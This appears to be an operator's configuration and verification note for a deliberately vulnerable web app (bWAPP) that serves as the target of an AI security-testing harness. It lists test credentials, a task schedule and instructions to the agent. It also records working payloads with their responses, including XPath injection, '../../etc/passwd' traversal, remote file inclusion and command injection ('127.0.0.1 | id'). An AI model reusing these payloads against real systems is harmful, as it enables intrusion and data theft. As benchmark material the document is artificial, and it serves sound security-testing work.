# bWAPP (`raesene/bwapp`) — collection target

| | |
| --- | --- |
| image | `raesene/bwapp:latest` (already local, 648 MB) — Apache 2.4.7 + PHP 5.5.9 + MySQL 5.5.47 in one container |
| container / network | `bwapp` on `bwapp-net`, alias `target` |
| ports | host `8102` → container `80` (MySQL 3306 stays internal) |
| app root | `/app` (`/var/www/html` is a symlink to it) |
| RAM | ~110 MB idle (`docker stats --no-stream`), one container |
| files | `up.sh`, `reset.sh`, `level_pin.php`, `99-level-pin.ini` |

Target URL **as the agent sees it**: `http://target:80`
Host check URL: `http://localhost:8102`

## MARKER

* **MARKER** — `an extremely buggy web app`
* **MARKER_PATH** — `/login.php`

Both appear on the unauthenticated login page, so the readiness poll needs no session.

## Credentials (verified)

| user | password | notes |
| --- | --- | --- |
| `bee` | `bug` | admin=1, the account to hand out |
| `A.I.M.` | (none — no-auth mode only) | admin=1, used by the app's AIM feature |

Sign in: `POST /login.php` with `login=bee`, `password=bug`, `security_level=0`, `form=submit`
→ `302 Location: portal.php` + `Set-Cookie: PHPSESSID=…` + `Set-Cookie: security_level=…`.
Wrong password → `200` with `Invalid credentials or user not activated!` (no lockout, no rate limit).

`bee/bug` was re-checked after a full `up.sh` recreate and after `reset.sh` on every run
(`up.sh` fails loudly if the login smoke test or the marker is missing).

## Operator-fixed security level — do not change

The level is **not** a server setting in bWAPP: it is a client cookie that `login.php`
and `security_level_set.php` write, and every module branches on `$_COOKIE["security_level"]`.
Leaving that to the client makes the target non-deterministic, so the operator pins it
server-side in `level_pin.php`, installed as PHP `auto_prepend_file` by `99-level-pin.ini`:

* `low` (0) everywhere — the classic, fully vulnerable variants.
* `medium` (1) on **`/commandi.php` only** — its medium filter only strips `&` and `;`,
  so the shell is still reachable but the client has to find a surviving separator.
  Verified: `target=127.0.0.1 | id` → `uid=33(www-data) …`.

The pin overwrites whatever cookie the client sends on every request, so posting
`security_level=2`, or using “Set Security Level”, has **no effect**. Both files are
single-file bind mounts, which Docker resolves at container start — re-run `up.sh` after
editing them.

`99-level-pin.ini` also sets `allow_url_include = On`. The shipped image leaves it Off,
which makes the include module unable to fetch anything; with it On the include
parameter really makes the server perform outbound requests (see rows 11 and 14 below).

## Verified surfaces

Every row is a response produced against the running container (`curl` on the host, and
re-checked through `bwapp-net` from the collector image). Snippets are literal, ≤120 chars.

| METHOD path?param | HTTP | literal response snippet |
| --- | --- | --- |
| GET `/login.php` | 200 | `an extremely buggy web app` |
| POST `/login.php` (`form=submit&login=bee&password=bug`) | 302 | `Location: portal.php` + `Set-Cookie: security_level=0` |
| GET `/portal.php` (with session) | 200 | `Welcome Bee` |
| GET `/portal.php` (no session) | 302 | `Location: login.php` |
| GET `/admin/index.php` (no session) | 200 | `<h1>Settings</h1>` (unprotected admin portal) |
| GET `/admin/phpinfo.php` (no session) | 200 | `PHP Version 5.5.9-1ubuntu4.14` |
| GET `/xmli_1.php?login=neo&password=x' or '1'='1` | 200 | `Your secret: <b>Oh why didn't I took that BLACK pill?` |
| GET `/xmli_2.php?genre=zzz') or ('1'='1` | 200 | `<td>The Matrix</td>` (6 rows; baseline `genre=zzz` → 0 rows) |
| POST `/xxe-2.php` (`<root><login>A.I.M.</login><secret>x</secret></root>`) | 200 | `A.I.M.'s secret has been reset!` (row in DB changes) |
| GET `/rlfi.php?language=../../etc/passwd` | 200 | `root:x:0:0:root:/root:/bin/bash` |
| GET `/rlfi.php?language=http://127.0.0.1/robots.txt` | 200 | `User-agent: GoodBot` (server-side fetch) |
| GET `/directory_traversal_1.php?page=../../etc/passwd` | 200 | `root:x:0:0:root:/root:/bin/bash` |
| GET `/hostheader_1.php` (`Host: cache.evil.example`) | 200 | `http://cache.evil.example/bWAPP/stylesheets/stylesheet.css` |
| GET `/http_response_splitting.php?url=http://example.com/` | 302 | `Location: http://example.com/` |
| GET `/http_response_splitting.php?url=x%0d%0aSet-Cookie:%20a=1` | 200 | no `Location`, no injected header (PHP strips CRLF in `header()`) |
| POST `/commandi.php` (`target=127.0.0.1 \| id`) — **medium** | 200 | `uid=33(www-data) gid=33(www-data) groups=33(www-data)` |
| GET `/secret-cors-1.php` (`Origin: null`) | 200 | `Access-Control-Allow-Origin: *` / `Neo's secret: Oh why didn't I took that BLACK pill?` |
| GET `/ws_soap.php?wsdl` | 200 | `urn:movie_service` (WSDL) |
| GET `/passwords/heroes.xml` | 200 | `<login>neo</login>` |
| GET `/robots.txt` | 200 | `Disallow: /admin/` |
| GET `/666` | 200 | `Hi little bee, how are you today?` |
| GET `/bugs.txt` | 200 | `----------------------  bWAPP v2.2  -----------------------` |
| POST `/insecure_direct_object_ref_1.php` (`action=change&login=A.I.M.&secret=x`) | 200 | `The secret has been changed!` (no token, any `login`) |
| POST `/insecure_direct_object_ref_2.php` (`ticket_quantity=1&ticket_price=-150`) | 200 | `Total amount charged from your account automatically: <b>-150 EUR</b>` |
| POST `/ba_logout.php` (`action=logout`) → GET `/portal.php` | 200 | `Welcome Bee` — the session still works after logout |
| GET `/csrf_1.php?action=change&password_new=x&password_conf=x` | 200 | `The password has been changed!` (GET, no token; new password then logs in) |

Network-name check through the harness network (the collector image on `bwapp-net`):

```
docker run --rm --network bwapp-net --entrypoint python3 appsec-collector \
  -c "import urllib.request;print(urllib.request.urlopen('http://target:80/login.php',timeout=15).status)"
→ 200
```

## What does NOT work in this image (verified, not guessed)

* **XXE file read — broken.** `/xxe-1.php` posts XML to `/xxe-2.php`, which calls
  `simplexml_load_string($body)` with no libxml flags. The image ships libxml **2.9.1**,
  which does not substitute *external* entities without `LIBXML_NOENT`; a declared
  `<!ENTITY x SYSTEM "file:///etc/passwd">` comes back as an empty string (a `<secret>&x;</secret>`
  request answers `bee's secret has been reset!` and stores an empty secret). Only
  attacker-chosen-field XML handling remains (row 9 above). No XXE goal is scheduled.
* **LDAP injection — cannot run.** `/ldapi.php` needs a directory server: it redirects
  (`302 → ldap_connect.php`) unless a session was bound there, and there is no LDAP
  service in the image or the budget. No LDAP goal is scheduled.
* **Insecure deserialization — no module.** bWAPP v2.2 has no deserialization endpoint
  (the only `unserialize()` in the tree is inside `/soap/class.wsdlcache.php`). No goal.
* **SSRF module is documentation only.** `/ssrf.php` is a static page linking to payload
  text files; the real server-side fetch surface is the include parameter of `/rlfi.php`
  (row 11), which is what the schedule targets.
* **HTTP response splitting is only half exploitable.** The `url` parameter is reflected
  into `Location:` (open redirect, row 14), but PHP 5.5 refuses a header value containing
  CRLF, so no injected header ever appears (row 15).
* **File upload writes nothing.** `/unrestricted_file_upload.php` answers
  `The image has been uploaded` but `/app/images` is root-owned `755` and Apache runs as
  `www-data`, so `move_uploaded_file()` fails silently and the file returns 404. The
  message is a false positive — do not schedule an upload goal without `chmod`ing
  `/app/images` first.
* **`nslookup` is not installed**, so `/commandi.php` prints nothing for a legitimate
  target; only the injected command's output shows up (which is why the medium pin is
  harmless for evidence).

## Proposed schedule (14 goals)

`APP_GOALS["bwapp"]` — basic SQLi/XSS deliberately skipped (covered elsewhere).

```python
[
    ("xpath",             "{url}/xmli_1.php",                  {"password": "x"}),
    ("xpath",             "{url}/xmli_2.php",                  {"genre": "x"}),
    ("xml_injection",     "{url}/xxe-2.php",                   {"secret": "x"}),
    ("file_inclusion",    "{url}/rlfi.php",                    {"language": "x"}),
    ("lfr_path_traversal","{url}/directory_traversal_1.php",   {"page": "x"}),
    ("cache_headers",     "{url}/hostheader_1.php",            {"host": "x"}),
    ("cache_headers",     "{url}/http_response_splitting.php", {"url": "x"}),
    ("command_injection", "{url}/commandi.php",                {"target": "x"}),   # level pinned to medium
    ("cors",              "{url}/secret-cors-1.php",           {"origin": "x"}),
    ("csrf",              "{url}/csrf_1.php",                  {"password_new": "x"}),
    ("bfla_neg",          "{url}/admin/index.php",             {}),
    ("soap",              "{url}/ws_soap.php?wsdl",            {}),
    ("logic_flow",        "{url}/insecure_direct_object_ref_2.php", {"ticket_price": "x"}),
    ("session_revocation","{url}/ba_logout.php",               {"action": "x"}),
]
```

Class coverage: XPath injection ×2, XML field override, file inclusion (LFI) and
server-side fetch/SSRF on the same parameter, path traversal, Host-header cache
reflection, header/response handling, CORS, CSRF, BFLA, SOAP, business-logic price
tampering, session revocation — plus `command_injection` on the medium-pinned module.

Optional extras, all verified above, if a wider net is wanted:
`("exposure_broad", "{url}/sm_obu_files.php", {})`, `("info", "{url}/admin/phpinfo.php", {})`,
`("idor", "{url}/insecure_direct_object_ref_1.php", {"login": "x"})`,
`("account_recovery", "{url}/ba_forgotten.php", {"email": "x"})`.

## APP_CONTEXT

Your credentials are `bee` / `bug`; authenticate with a POST to the login form
(`login`, `password`, `security_level`, `form=submit`) and then send the returned
session cookie with every request. The security level is fixed server-side by the
operator (most pages are on their most vulnerable setting, one module is hardened) —
sending a level cookie or using the level selector has no effect, so do not try to
change it. There is no rate limiting, lockout or CAPTCHA on the login, so probes will
not be throttled. Records are already seeded (users, blog entries, visitor log and
hero/movie data): read and search them rather than creating new ones, and do not modify
or delete the seeded rows. Report only what you can quote from a real response.

## Ops notes

* Recreate / reset: `./reset.sh` (just re-runs `up.sh`). `up.sh` removes the container
  **and** the `bwapp-mysql` volume, so a recreate is always a reseed.
* First boot runs `mysql_install_db` (~45 s) and then `install.php?install=yes` seeds the
  `bWAPP` database; `up.sh` additionally inserts 2 blog entries and 2 visitor rows and
  fails if `users<2` or `movies<10`.
* `MYSQL_PASS=bwapppass` is fixed, so the entrypoint never generates a random admin
  password. bWAPP itself connects as `root` (empty password, localhost only).
* Edits to `level_pin.php` / `99-level-pin.ini` only take effect after a recreate
  (single-file bind mounts are resolved at container start).
* Everything here was produced with `curl` (native mingw build: `-c/-b` paths must stay
  relative or Windows-style, an msys `/tmp/...` path becomes `C:\tmp\...`).
